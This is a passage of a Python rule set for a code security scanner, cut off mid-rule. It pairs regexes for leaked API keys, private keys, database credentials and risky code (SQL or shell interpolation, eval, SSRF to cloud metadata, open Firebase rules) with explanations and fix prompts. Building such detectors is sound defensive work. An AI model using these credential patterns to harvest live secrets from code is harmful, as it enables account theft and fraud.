"""Detection rules.

Every rule pairs a regex with a plain-English explanation and a
ready-to-paste fix prompt for the user's AI coding tool (Cursor, Claude
Code, Lovable, Bolt, ...). The placeholders {path} and {line} are filled
in per finding.

Severities: critical > high > medium > low > info.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from typing import FrozenSet, Optional

SEVERITY_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}

# Points subtracted from the 100-point Vibe Score per finding.
SEVERITY_WEIGHTS = {"critical": 25, "high": 15, "medium": 7, "low": 3, "info": 0}

JS = frozenset({".js", ".jsx", ".ts", ".tsx", ".mjs", ".cjs", ".vue", ".svelte", ".html"})
PY = frozenset({".py"})
JS_PY = frozenset(JS | PY)

# If the matched text itself looks like a placeholder, it isn't a leak.
PLACEHOLDER_HINTS = (
    "example",
    "your_",
    "your-",
    "yourkey",
    "placeholder",
    "xxxx",
    "<",
    ">",
    "${",
    "process.env",
    "os.environ",
    "import.meta",
    "dummy",
    "insert_",
    "replace_",
    "_here",
)


@dataclass(frozen=True)
class Rule:
    id: str
    title: str
    severity: str
    pattern: "re.Pattern[str]"
    description: str
    fix_prompt: str
    extensions: Optional[FrozenSet[str]] = None  # None = any scannable file
    is_secret: bool = False  # redact the matched text in reports; skipped inside .env files
    frontend_boost: bool = False  # bump severity one level in browser-served files
    frontend_only: bool = False  # only fires in browser-served files


# The password inside a connection string, when it is obviously an
# illustration. The URI rules match any `user:pass@host`, which is also the
# exact shape every piece of database documentation uses — a scan of one real
# repository produced twenty-five of these from README files, deployment docs
# and a .env.production.example, against six from code. Crying wolf twenty-five
# times is how a scanner teaches people to ignore it.
#
# Matched whole, never as a substring. "password" is a placeholder;
# "MyPassword2024!" is somebody's actual credential, and a substring check
# would throw it away — which is the one error here that can't be noticed
# afterwards.
PLACEHOLDER_SECRETS = frozenset({
    "pass", "passwd", "password", "pwd", "secret", "changeme", "change_me",
    "mypassword", "mysecret", "yourpassword", "your_password", "db_password",
    "dbpassword", "user", "username", "admin", "root", "test", "testing",
    "postgres", "mongo", "mongodb", "mysql", "redis", "hunter2",
    "password123", "123456", "abc123", "none", "null", "todo",
})
URI_CREDENTIAL_RE = re.compile(r"://([^:/@\s]+):([^@\s]+)@")
_REPEATED_CHAR_RE = re.compile(r"(.)\1{2,}\Z")
_TEMPLATE_TOKEN_RE = re.compile(r"[A-Z][A-Z0-9_]{2,}\Z")


def _is_placeholder_secret(value: str) -> bool:
    """Is this password an illustration rather than a credential?"""
    if value.lower() in PLACEHOLDER_SECRETS:
        return True
    if _REPEATED_CHAR_RE.match(value):        # xxxx, ****, ####
        return True
    if _TEMPLATE_TOKEN_RE.match(value):       # PASSWORD, DB_PASSWORD
        return True
    return False


def looks_like_placeholder(matched_text: str) -> bool:
    lowered = matched_text.lower()
    if any(hint in lowered for hint in PLACEHOLDER_HINTS):
        return True
    found = URI_CREDENTIAL_RE.search(matched_text)
    return bool(found and _is_placeholder_secret(found.group(2)))


# Special rule handled by the scanner: hardcoded JWTs get their payload
# decoded, and Supabase service_role vs anon keys are reported differently.
JWT_RULE_ID = "hardcoded-jwt"

SUPABASE_SERVICE_ROLE = Rule(
    id="supabase-service-role-key",
    title="Supabase service_role key exposed",
    severity="critical",
    pattern=re.compile(r"(?!x)x"),  # never matched directly; produced by the scanner
    description=(
        "This is a Supabase service_role key. It bypasses ALL of your Row Level "
        "Security rules — anyone holding it can read, change, or delete every row "
        "in your database. It must only ever live in server-side environment "
        "variables, never in code or anything shipped to the browser."
    ),
    fix_prompt=(
        "A Supabase service_role key is hardcoded in {path} on line {line}. Remove it "
        "from the code, move any queries that need it into a server-side route or edge "
        "function that reads it from an environment variable named "
        "SUPABASE_SERVICE_ROLE_KEY, and make sure client code only ever uses the anon "
        "key with Row Level Security enabled. Remind me to rotate this key in the "
        "Supabase dashboard (Settings > API) because it has been exposed."
    ),
    is_secret=True,
)

SUPABASE_ANON_INFO = Rule(
    id="supabase-anon-key",
    title="Supabase anon key found (check RLS)",
    severity="info",
    pattern=re.compile(r"(?!x)x"),  # never matched directly; produced by the scanner
    description=(
        "This looks like a Supabase anon key. That key is designed to be public, so "
        "this is not a leak by itself — but it means your only protection is Row "
        "Level Security. If RLS is off or misconfigured on any table, anyone can "
        "read or write your data using this key."
    ),
    fix_prompt=(
        "My app uses a Supabase anon key (seen in {path} line {line}). Review every "
        "table in my Supabase project and confirm Row Level Security is enabled with "
        "explicit policies for select, insert, update and delete. List any table that "
        "has RLS disabled or a policy that allows public access it shouldn't."
    ),
    is_secret=True,
)


# Sources a value can come from that an attacker gets to choose. Deliberately
# narrow: each of these is a name that means "this came from outside", not a
# guess about what a variable might hold. Widening it costs precision, which
# is the entire point of splitting the rule in two.
UNTRUSTED_SOURCE_RE = re.compile(
    r"\blocation\b"
    r"|document\.(?:URL|referrer|cookie|location)"
    r"|window\.name"
    r"|\breq(?:uest)?\."
    r"|useParams\b|useSearchParams\b|searchParams\b|URLSearchParams\b"
    r"|\.value\b"
    r"|(?:local|session)Storage\.getItem"
    r"|decodeURIComponent\b|\bunescape\("
)

INNERHTML_RULE_ID = "innerhtml-assignment"

INNERHTML_UNTRUSTED = Rule(
    id="innerhtml-untrusted-input",
    title="HTML built from user-controlled data (XSS risk)",
    severity="medium",
    pattern=re.compile(r"(?!x)x"),  # never matched directly; produced by the scanner
    description=(
        "HTML is being built from a value that comes from outside your app — the "
        "URL, a form field, a request, or browser storage. Anyone who controls "
        "that value can inject a script that runs for whoever views the page, "
        "stealing their session or defacing the app for them."
    ),
    fix_prompt=(
        "In {path} on line {line}, HTML is built from a value that comes from "
        "outside the app (the URL, a form field, a request, or storage) and "
        "assigned to innerHTML. Use textContent if the value is meant to be text, "
        "or sanitize it with DOMPurify before inserting it as HTML. Check the rest "
        "of the file for the same pattern."
    ),
    extensions=JS,
)


RULES = [
    # ------------------------------------------------------------------
    # Hardcoded secrets and API keys
    # ------------------------------------------------------------------
    Rule(
        id="anthropic-api-key",
        title="Anthropic API key hardcoded",
        severity="high",
        pattern=re.compile(r"\bsk-ant-[A-Za-z0-9_\-]{16,}"),
        description=(
            "An Anthropic API key is written directly in your code. Anyone who can "
            "see this file — or your site's source, if it ships to the browser — can "
            "use the key and run up your bill."
        ),
        fix_prompt=(
            "An Anthropic API key is hardcoded in {path} on line {line}. Move every "
            "Anthropic API call to server-side code that reads the key from an "
            "environment variable named ANTHROPIC_API_KEY, delete the hardcoded value, "
            "and add a .env entry locally. Remind me to rotate the key at "
            "console.anthropic.com because it has been exposed."
        ),
        is_secret=True,
        frontend_boost=True,
    ),
    Rule(
        id="openai-api-key",
        title="OpenAI API key hardcoded",
        severity="high",
        pattern=re.compile(r"\bsk-(?!ant-|or-v1-)(?:proj-|svcacct-)?[A-Za-z0-9_\-]{32,}"),
        description=(
            "An OpenAI API key is written directly in your code. Anyone who can see "
            "this file can spend your OpenAI credits."
        ),
        fix_prompt=(
            "An OpenAI API key is hardcoded in {path} on line {line}. Move the OpenAI "
            "calls to server-side code that reads the key from an environment variable "
            "named OPENAI_API_KEY and delete the hardcoded value. Remind me to rotate "
            "the key at platform.openai.com because it has been exposed."
        ),
        is_secret=True,
        frontend_boost=True,
    ),
    Rule(
        id="stripe-live-key",
        title="Stripe LIVE secret key exposed",
        severity="critical",
        pattern=re.compile(r"\b[sr]k_live_[0-9a-zA-Z]{16,}"),
        description=(
            "This is a LIVE Stripe secret key. Anyone who has it can create charges, "
            "issue refunds, and read customer data on your real Stripe account. This "
            "is about as serious as a leak gets."
        ),
        fix_prompt=(
            "A live Stripe secret key is hardcoded in {path} on line {line}. Move all "
            "Stripe API calls to server-side code that reads the key from an "
            "environment variable named STRIPE_SECRET_KEY, and make sure only the "
            "publishable key (pk_live_...) ever appears in browser code. Remind me to "
            "roll this key immediately in the Stripe dashboard (Developers > API keys) "
            "because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="stripe-test-key",
        title="Stripe test secret key hardcoded",
        severity="low",
        pattern=re.compile(r"\b[sr]k_test_[0-9a-zA-Z]{16,}"),
        description=(
            "This is a Stripe TEST key, so no real money is at risk — but hardcoding "
            "it is the same habit that leaks live keys later. Fix the pattern now, "
            "before you switch to live mode."
        ),
        fix_prompt=(
            "A Stripe test secret key is hardcoded in {path} on line {line}. Refactor "
            "so the key is read from an environment variable named STRIPE_SECRET_KEY, "
            "so that switching to the live key later doesn't put a secret in the code."
        ),
        is_secret=True,
    ),
    Rule(
        id="aws-access-key-id",
        title="AWS access key ID hardcoded",
        severity="high",
        pattern=re.compile(r"\b(?:AKIA|ASIA)[0-9A-Z]{16}\b"),
        description=(
            "This looks like an AWS access key ID. If the matching secret key is "
            "nearby, an attacker can use your AWS account — spinning up servers on "
            "your card or stealing data from S3."
        ),
        fix_prompt=(
            "An AWS access key appears in {path} on line {line}. Remove it, load AWS "
            "credentials from environment variables or an IAM role instead, and remind "
            "me to deactivate this key pair in the AWS IAM console because it has been "
            "exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="google-api-key",
        title="Google API key hardcoded",
        severity="high",
        pattern=re.compile(r"\bAIza[0-9A-Za-z_\-]{35}"),
        description=(
            "A Google API key is written in your code. Depending on which APIs it can "
            "call, someone could run up charges on your Google Cloud account. Some "
            "Google keys (like Maps browser keys) are meant to be public, but only if "
            "they're locked down with referrer and API restrictions."
        ),
        fix_prompt=(
            "A Google API key appears in {path} on line {line}. If it's used "
            "server-side, move it to an environment variable. If it must be public "
            "(e.g. a Maps browser key), remind me to add HTTP-referrer and "
            "API restrictions to it in the Google Cloud console so it can't be abused."
        ),
        is_secret=True,
    ),
    Rule(
        id="github-token",
        title="GitHub token hardcoded",
        severity="high",
        pattern=re.compile(r"\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{36,}|\bgithub_pat_[A-Za-z0-9_]{22,}"),
        description=(
            "A GitHub token is written in your code. Anyone with it may be able to "
            "read or push to your repositories as you."
        ),
        fix_prompt=(
            "A GitHub token is hardcoded in {path} on line {line}. Remove it, read it "
            "from an environment variable instead, and remind me to revoke this token "
            "at github.com/settings/tokens because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="slack-token",
        title="Slack token hardcoded",
        severity="high",
        pattern=re.compile(r"\bxox[baprs]-[A-Za-z0-9\-]{10,}"),
        description=(
            "A Slack token is written in your code. Anyone with it can read or post "
            "messages in your Slack workspace as your app or as you."
        ),
        fix_prompt=(
            "A Slack token is hardcoded in {path} on line {line}. Remove it, read it "
            "from an environment variable instead, and remind me to revoke and "
            "regenerate it in the Slack app settings because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="telegram-bot-token",
        title="Telegram bot token hardcoded",
        severity="high",
        pattern=re.compile(r"\b\d{8,10}:[A-Za-z0-9_\-]{35}\b"),
        description=(
            "A Telegram bot token is written in your code. Anyone with it can fully "
            "control your bot — read its messages and send messages as the bot."
        ),
        fix_prompt=(
            "A Telegram bot token is hardcoded in {path} on line {line}. Remove it and "
            "read it from an environment variable instead. Remind me to revoke the "
            "token with @BotFather (/revoke) because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="private-key-block",
        title="Private key file committed",
        severity="critical",
        pattern=re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"),
        description=(
            "This is a cryptographic private key sitting in your project. Private "
            "keys are the master credential for whatever they protect — TLS, SSH, "
            "service accounts — and must never be in a repository."
        ),
        fix_prompt=(
            "A private key is committed at {path}. Remove the file from the "
            "repository, add its filename and common key patterns (*.pem, *.key) to "
            ".gitignore, and load the key from a secret store or environment variable "
            "at runtime. Remind me to rotate/reissue this key because it has been "
            "exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="mongodb-uri-credentials",
        title="MongoDB connection string with password",
        severity="high",
        pattern=re.compile(r"mongodb(?:\+srv)?://[^\s:/@\"']+:[^\s@\"']{4,}@"),
        description=(
            "A MongoDB connection string containing a username and password is "
            "written in your code. Anyone who sees it can connect directly to your "
            "database."
        ),
        fix_prompt=(
            "A MongoDB connection string with embedded credentials is hardcoded in "
            "{path} on line {line}. Move it to an environment variable named "
            "MONGODB_URI and read it from there. Remind me to change the database "
            "user's password because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="postgres-uri-credentials",
        title="Postgres connection string with password",
        severity="high",
        pattern=re.compile(r"postgres(?:ql)?://[^\s:/@\"']+:[^\s@\"']{4,}@"),
        description=(
            "A Postgres connection string containing a username and password is "
            "written in your code. Anyone who sees it can connect directly to your "
            "database."
        ),
        fix_prompt=(
            "A Postgres connection string with embedded credentials is hardcoded in "
            "{path} on line {line}. Move it to an environment variable named "
            "DATABASE_URL and read it from there. Remind me to change the database "
            "user's password because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id=JWT_RULE_ID,
        title="Hardcoded JWT token",
        severity="medium",
        pattern=re.compile(r"\beyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{4,}"),
        description=(
            "A JSON Web Token is written directly in your code. Tokens grant access "
            "to whatever issued them, and they don't belong in source files."
        ),
        fix_prompt=(
            "A JWT is hardcoded in {path} on line {line}. Work out what issued it, "
            "move it to an environment variable if it's a long-lived credential, and "
            "remind me to revoke or rotate it because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="jwt-secret-hardcoded",
        title="JWT signing secret hardcoded",
        severity="high",
        pattern=re.compile(
            r"(?i)\bjwt[_-]?secret\s*[:=]\s*[\"'][^\"']{6,}[\"']"
            r"|jwt\.sign\([^)\n]*,\s*[\"'][^\"']{6,}[\"']"
        ),
        description=(
            "The secret used to sign your login tokens is written in the code. "
            "Anyone who reads it can forge a valid login token for ANY user of your "
            "app, including admins."
        ),
        fix_prompt=(
            "The JWT signing secret is hardcoded in {path} on line {line}. Read it "
            "from an environment variable named JWT_SECRET instead, generate a new "
            "long random value for production, and remove the hardcoded string. Note "
            "that changing the secret will log out existing sessions, which is the "
            "correct thing to do after a leak."
        ),
        is_secret=True,
        extensions=JS_PY,
    ),
    Rule(
        id="hardcoded-password",
        title="Hardcoded password",
        severity="medium",
        pattern=re.compile(r"(?i)\b(?:password|passwd|db_pass(?:word)?|admin_pass(?:word)?)\s*[:=]\s*[\"'][^\"']{6,}[\"']"),
        description=(
            "A password appears to be written directly in the code. If this is a "
            "real credential, anyone with access to the code has it too."
        ),
        fix_prompt=(
            "A password looks hardcoded in {path} on line {line}. If it's a real "
            "credential, move it to an environment variable and change the password "
            "wherever it's used. If it's test data, rename it so it's obviously fake "
            "(e.g. 'test-password-not-real')."
        ),
        is_secret=True,
        extensions=JS_PY,
    ),
    Rule(
        id="public-env-var-holds-secret",
        title="Secret in a PUBLIC env variable",
        severity="high",
        pattern=re.compile(r"\b(?:VITE_|NEXT_PUBLIC_|REACT_APP_|EXPO_PUBLIC_)[A-Z0-9_]*(?:SECRET|SERVICE_ROLE|PRIVATE)[A-Z0-9_]*"),
        description=(
            "Environment variables prefixed VITE_, NEXT_PUBLIC_, REACT_APP_ or "
            "EXPO_PUBLIC_ are compiled INTO your frontend bundle — they are public by "
            "definition. This one's name suggests it holds a secret, which means the "
            "secret ships to every visitor's browser."
        ),
        fix_prompt=(
            "The environment variable referenced in {path} on line {line} uses a "
            "public prefix (VITE_/NEXT_PUBLIC_/REACT_APP_/EXPO_PUBLIC_) but appears to "
            "hold a secret. Move the secret to a server-only environment variable "
            "(no public prefix), move the code that uses it into a server-side route "
            "or API handler, and rotate the secret since it has shipped to browsers."
        ),
    ),
    # ------------------------------------------------------------------
    # Architecture and configuration mistakes
    # ------------------------------------------------------------------
    Rule(
        id="dangerously-allow-browser",
        title="LLM SDK running in the browser",
        severity="critical",
        pattern=re.compile(r"dangerouslyAllowBrowser\s*:\s*true"),
        description=(
            "dangerouslyAllowBrowser: true means the AI SDK runs in the visitor's "
            "browser — which means your API key is shipped to every visitor. The "
            "flag is named 'dangerously' for exactly this reason. Anyone can open "
            "DevTools, copy your key, and spend your credits."
        ),
        fix_prompt=(
            "My app calls an LLM API directly from the browser using "
            "dangerouslyAllowBrowser: true ({path} line {line}). Create a server-side "
            "API route that makes the LLM call using an environment-variable key, "
            "change the frontend to call that route instead, remove the "
            "dangerouslyAllowBrowser flag, and add basic rate limiting to the new "
            "route. Remind me to rotate the API key because it has shipped to "
            "browsers."
        ),
        extensions=JS,
    ),
    Rule(
        id="llm-api-call-in-frontend",
        title="LLM API called from frontend code",
        severity="high",
        pattern=re.compile(r"api\.anthropic\.com|api\.openai\.com|generativelanguage\.googleapis\.com"),
        description=(
            "Your frontend talks to an LLM API directly. Browser code can't keep a "
            "secret, so the API key that authorizes these calls is visible to every "
            "visitor via DevTools."
        ),
        fix_prompt=(
            "My frontend calls an LLM API directly ({path} line {line}). Create a "
            "server-side API route that proxies the LLM call using a key from an "
            "environment variable, update the frontend to call that route, and add "
            "basic rate limiting so strangers can't drain my credits through it."
        ),
        frontend_only=True,
    ),
    Rule(
        id="flask-debug-enabled",
        title="Debug mode enabled",
        severity="medium",
        pattern=re.compile(r"\.run\([^)\n]*debug\s*=\s*True|^\s*DEBUG\s*=\s*True", re.MULTILINE),
        description=(
            "Debug mode is switched on. In production this shows full error pages "
            "with your code and variables to visitors, and Flask's debugger even "
            "allows running arbitrary code on your server."
        ),
        fix_prompt=(
            "Debug mode is enabled in {path} on line {line}. Make debug mode depend "
            "on an environment variable that defaults to off (e.g. "
            "debug=os.environ.get('FLASK_DEBUG') == '1') so production never runs "
            "with it enabled."
        ),
        extensions=PY,
    ),
    Rule(
        id="cors-allow-all",
        title="CORS allows every website",
        severity="medium",
        pattern=re.compile(r"Access-Control-Allow-Origin[\"']?\s*[:,]\s*[\"']\*|origin\s*:\s*[\"']\*[\"']|\bcors\(\s*\)"),
        description=(
            "Your API accepts requests from any website on the internet. Combined "
            "with cookie-based login, a malicious site can make requests to your API "
            "as your logged-in users."
        ),
        fix_prompt=(
            "CORS is configured to allow all origins in {path} on line {line}. "
            "Restrict it to my actual frontend domain(s), e.g. cors({{ origin: "
            "['https://myapp.com'] }}), and keep localhost only for development."
        ),
        extensions=frozenset(JS_PY),
    ),
    Rule(
        id="tls-verification-disabled",
        title="TLS certificate checking disabled",
        severity="high",
        # vibecheck-ignore-next-line: tls-verification-disabled — the detector, not the mistake.
        pattern=re.compile(r"verify\s*=\s*False|rejectUnauthorized\s*:\s*false|NODE_TLS_REJECT_UNAUTHORIZED"),
        description=(
            "Your code turns off TLS certificate verification, which silently "
            "removes the protection HTTPS provides. Anyone between your server and "
            "the API it calls can read or alter the traffic — including API keys in "
            "headers."
        ),
        fix_prompt=(
            "TLS verification is disabled in {path} on line {line}. Remove this "
            "setting and fix the underlying certificate problem properly (usually a "
            "missing CA bundle or wrong hostname) instead of turning verification "
            "off."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="sql-string-building",
        title="SQL built by string interpolation",
        severity="high",
        pattern=re.compile(
            r"\.execute\(\s*f[\"']"
            r"|\.execute\([^,)\n]*[\"']\s*\+"
            r"|\.execute\([^,)\n]*%\s"
            r"|\.query\(\s*`[^`\n]*\$\{"
        ),
        description=(
            "A database query is being built by pasting values into the SQL string. "
            "If any of those values comes from a user, they can inject their own SQL "
            "— reading, changing, or deleting anything in your database."
        ),
        fix_prompt=(
            "A SQL query is built with string interpolation in {path} on line "
            "{line}. Rewrite it to use parameterized queries (placeholders like ? or "
            "$1 with values passed separately), and check the rest of the file for "
            "the same pattern."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="shell-command-interpolation",
        title="Shell command built from variables",
        severity="high",
        pattern=re.compile(r"os\.system\(\s*f[\"']|\bexecSync?\(\s*`[^`\n]*\$\{"),
        description=(
            "A shell command is being built by pasting variables into the command "
            "string. If any variable comes from user input, an attacker can run "
            "their own commands on your server."
        ),
        fix_prompt=(
            "A shell command is built from variables in {path} on line {line}. "
            "Replace it with an API that passes arguments as a list (e.g. "
            "subprocess.run([...]) or execFile) so user input can never be "
            "interpreted as part of the command."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="subprocess-shell-true",
        title="subprocess with shell=True",
        severity="low",
        pattern=re.compile(r"\bshell\s*=\s*True"),
        description=(
            "Running subprocesses with shell=True is risky if any part of the "
            "command can be influenced by user input. Worth a look even if it's "
            "currently safe."
        ),
        fix_prompt=(
            "subprocess is called with shell=True in {path} on line {line}. If the "
            "command includes any variable data, rewrite it as "
            "subprocess.run([...]) with a list of arguments and shell=False."
        ),
        extensions=PY,
    ),
    Rule(
        id="innerhtml-assignment",
        title="HTML built from a variable",
        severity="low",
        # A pure string literal with no interpolation can't carry user input,
        # so `el.innerHTML = '<p>Loading…</p>'` is not worth flagging.
        pattern=re.compile(
            r"\.innerHTML\s*\+?=(?!\s*(?:\"[^\"$]*\"|'[^'$]*'|`[^`$]*`)\s*;?\s*$)"
            r"|dangerouslySetInnerHTML"
        ),
        description=(
            "HTML is being built from a variable rather than a fixed string. That "
            "is only a problem if the variable can hold something a stranger chose "
            "— the scanner can see the pattern but not where the value came from, "
            "so this is worth a look rather than a finding. If the value is ever "
            "user input, it is an XSS hole; if it is your own markup, it is fine."
        ),
        fix_prompt=(
            "innerHTML is assigned in {path} on line {line}. If the content includes "
            "any user-provided data, switch to textContent, or sanitize the HTML "
            "with a library like DOMPurify before inserting it."
        ),
        extensions=JS,
    ),
    Rule(
        id="eval-usage",
        title="eval() used",
        severity="low",
        pattern=re.compile(r"(?<![A-Za-z0-9_.])eval\s*\("),
        description=(
            "eval() executes whatever string it's given as code. If that string can "
            "be influenced by user input, it's full code execution in your app."
        ),
        fix_prompt=(
            "eval() is used in {path} on line {line}. Replace it with a safer "
            "alternative (JSON.parse for data, a lookup table for dynamic behavior). "
            "If it must stay, confirm the input can never contain user-provided "
            "text."
        ),
        extensions=JS_PY,
    ),
    # ------------------------------------------------------------------
    # Added December 2026: keys and mistakes the first rule set missed.
    # ------------------------------------------------------------------
    Rule(
        id="ai-provider-api-key",
        title="AI provider API key hardcoded",
        severity="high",
        pattern=re.compile(
            r"\bsk-or-v1-[0-9a-f]{64}\b"          # OpenRouter
            r"|\bhf_[A-Za-z0-9]{34,}\b"           # Hugging Face
            r"|\bgsk_[A-Za-z0-9]{48,}\b"          # Groq
            r"|\bxai-[A-Za-z0-9]{70,}\b"          # xAI
            r"|\br8_[A-Za-z0-9]{37,}\b"           # Replicate
            r"|\bpplx-[A-Za-z0-9]{48,}\b"         # Perplexity
        ),
        description=(
            "An API key for an AI model provider (OpenRouter, Hugging Face, Groq, xAI, "
            "Replicate or Perplexity) is written directly in your code. Anyone who can "
            "see this file — or your site's source, if it ships to the browser — can "
            "run models on your account and run up your bill."
        ),
        fix_prompt=(
            "An AI provider API key is hardcoded in {path} on line {line}. Move every "
            "call that uses it to server-side code that reads the key from an "
            "environment variable, delete the hardcoded value, and make the frontend "
            "call that server route instead. Remind me to revoke the key in that "
            "provider's dashboard and make a new one, because it has been exposed."
        ),
        is_secret=True,
        frontend_boost=True,
    ),
    Rule(
        id="email-sms-api-key",
        title="Email or SMS service key hardcoded",
        severity="high",
        pattern=re.compile(
            r"\bSG\.[A-Za-z0-9_\-]{22}\.[A-Za-z0-9_\-]{43}\b"   # SendGrid
            r"|\bSK[0-9a-f]{32}\b"                              # Twilio API key
        ),
        description=(
            "A SendGrid or Twilio key is written in your code. With it, anyone can send "
            "email or text messages as you — phishing your own users from your own "
            "domain — and you pay for every message."
        ),
        fix_prompt=(
            "A SendGrid or Twilio key is hardcoded in {path} on line {line}. Move the "
            "sending code to the server, read the key from an environment variable, and "
            "delete the hardcoded value. Remind me to revoke the key in the provider's "
            "dashboard and create a new one, because it has been exposed."
        ),
        is_secret=True,
        frontend_boost=True,
    ),
    Rule(
        id="package-registry-token",
        title="GitLab or npm token hardcoded",
        severity="high",
        pattern=re.compile(r"\bglpat-[A-Za-z0-9_\-]{20,}\b|\bnpm_[A-Za-z0-9]{36}\b"),
        description=(
            "A GitLab or npm access token is written in your code. A GitLab token can "
            "read or change your repositories; an npm token can publish packages in your "
            "name, which is how malware gets into other people's projects."
        ),
        fix_prompt=(
            "A GitLab or npm token is hardcoded in {path} on line {line}. Remove it, "
            "read it from an environment variable or the CI's secret store instead, and "
            "remind me to revoke it (GitLab: User settings > Access tokens; npm: "
            "npmjs.com > Access Tokens) because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="chat-webhook-url",
        title="Slack or Discord webhook URL in code",
        severity="medium",
        pattern=re.compile(
            r"https://hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/[A-Za-z0-9]{20,}"
            r"|https://(?:canary\.|ptb\.)?discord(?:app)?\.com/api/webhooks/\d{17,20}/[A-Za-z0-9_\-]{60,}"
        ),
        description=(
            "An incoming-webhook URL for Slack or Discord is written in your code. The "
            "URL is the password: anyone who has it can post messages into that channel "
            "as your app, including convincing phishing links."
        ),
        fix_prompt=(
            "A Slack or Discord webhook URL is hardcoded in {path} on line {line}. Move "
            "it to a server-side environment variable and post to it only from server "
            "code. Remind me to delete this webhook and create a new one in the "
            "channel's integration settings, because the old URL has been exposed."
        ),
        is_secret=True,
        frontend_boost=True,
    ),
    Rule(
        id="database-uri-credentials",
        title="Database connection string with password",
        severity="high",
        pattern=re.compile(r"\b(?:mysql|mariadb|redis|rediss|amqps?)://[^:/@\s\"'`]+:[^@\s\"'`]+@[^\s\"'`]+"),
        description=(
            "A MySQL, Redis or RabbitMQ connection string with the password inside it "
            "is written in your code. Anyone who can read the file can connect to that "
            "server as your app."
        ),
        fix_prompt=(
            "A connection string with an embedded password is in {path} on line {line}. "
            "Read the whole connection string from an environment variable instead "
            "(e.g. DATABASE_URL or REDIS_URL) and delete it from the code. Remind me to "
            "change that password, because it has been exposed."
        ),
        is_secret=True,
    ),
    Rule(
        id="firebase-rules-open",
        title="Firebase security rules let anyone in",
        severity="critical",
        pattern=re.compile(
            r"allow\s+[a-z ,]*\b(?:write|create|update|delete)\b[a-z ,]*:\s*if\s+true\b"
            r"|allow\s+[a-z ,]*\b(?:read|write)\b[a-z ,]*:\s*if\s+request\.time\s*<\s*timestamp\.date\("
            r"|[\"']\.write[\"']\s*:\s*(?:true|[\"']true[\"'])"
        ),
        description=(
            "Your Firebase rules let anyone change your data — or they are the 'test "
            "mode' rules Firebase hands out, which leave the whole database open until a "
            "date. Your app's Firebase config is public by design, so these rules are "
            "the only thing standing between a stranger and every record."
        ),
        fix_prompt=(
            "The Firebase security rules in {path} (line {line}) allow anyone to write, "
            "or are the temporary test-mode rules. Rewrite them so every read and write "
            "requires a signed-in user (request.auth != null) and each user can only "
            "touch their own documents (match on request.auth.uid). Show me the new "
            "rules, then remind me to deploy them with 'firebase deploy --only "
            "firestore:rules,database,storage' and to test them in the Rules Playground."
        ),
        extensions=frozenset({".rules", ".json"}),
    ),
    Rule(
        id="supabase-rls-disabled",
        title="Row Level Security turned off on a Supabase table",
        severity="high",
        pattern=re.compile(r"(?i)\bdisable\s+row\s+level\s+security\b"),
        description=(
            "A SQL migration turns Row Level Security OFF for a table. With RLS off, the "
            "anon key that ships in every Supabase frontend can read and change every "
            "row of that table."
        ),
        fix_prompt=(
            "A migration in {path} (line {line}) disables Row Level Security. Write a new "
            "migration that enables RLS on that table again and adds policies so each "
            "signed-in user can only read and change their own rows (auth.uid() = "
            "user_id). Show me the migration before applying it."
        ),
        extensions=frozenset({".sql"}),
    ),
    Rule(
        id="unsafe-deserialization",
        title="Unsafe deserialization",
        severity="medium",
        pattern=re.compile(
            r"\bpickle\.loads\("
            r"|\byaml\.load\((?![^\n]*Loader\s*=\s*(?:yaml\.)?C?SafeLoader)"
            r"|\byaml\.unsafe_load\("
            r"|\bmarshal\.loads\("
        ),
        description=(
            "pickle, marshal and yaml.load can run code hidden inside the data they "
            "read. If that data can come from a user, a file upload or a cache someone "
            "else can write to, it is a way to run code on your server."
        ),
        fix_prompt=(
            "{path} line {line} deserializes data with pickle, marshal or yaml.load. "
            "Switch to a format that can't carry code — json for data, yaml.safe_load "
            "for YAML — and confirm the input never comes from a user or another system "
            "I don't control."
        ),
        extensions=PY,
    ),
    Rule(
        id="jwt-verification-disabled",
        title="JWT accepted without checking its signature",
        severity="high",
        pattern=re.compile(
            r"[\"']verify_signature[\"']\s*:\s*False"
            r"|algorithms\s*[=:]\s*\[\s*[\"']none[\"']"
            r"|ignoreExpiration\s*:\s*true"
        ),
        description=(
            "This code accepts login tokens without fully checking them: either the "
            "signature isn't verified, the 'none' algorithm is allowed, or expiry is "
            "ignored. Anyone can then write their own token and be whoever they like."
        ),
        fix_prompt=(
            "{path} line {line} decodes a JWT without full verification. Verify the "
            "signature with the real secret or public key, allow only the algorithm I "
            "actually sign with (e.g. HS256 or RS256, never 'none'), and keep expiry "
            "checks on."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="ssrf-user-url",
        title="Server fetches a URL the user chose",
        severity="medium",
        pattern=re.compile(
            r"\b(?:fetch|axios(?:\.(?:get|post|put|request))?|got|requests\.(?:get|post|put|request)"
            r"|httpx\.(?:get|post)|urlopen)\(\s*"
            r"(?:req\.(?:query|body|params)\b|request\.(?:args|form|json|GET|POST)\b"
            r"|searchParams\.get\()"
        ),
        description=(
            "The server fetches a URL that comes straight from the request. An attacker "
            "can point it at your internal services or your cloud provider's metadata "
            "address (which hands out credentials) and have your server read them back."
        ),
        fix_prompt=(
            "{path} line {line} fetches a URL taken from the request. Only allow URLs on "
            "an explicit list of hosts I expect, require https, and refuse private, "
            "loopback and link-local addresses (including 169.254.169.254) after "
            "resolving the hostname."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="open-redirect",
        title="Redirect to a URL the user chose",
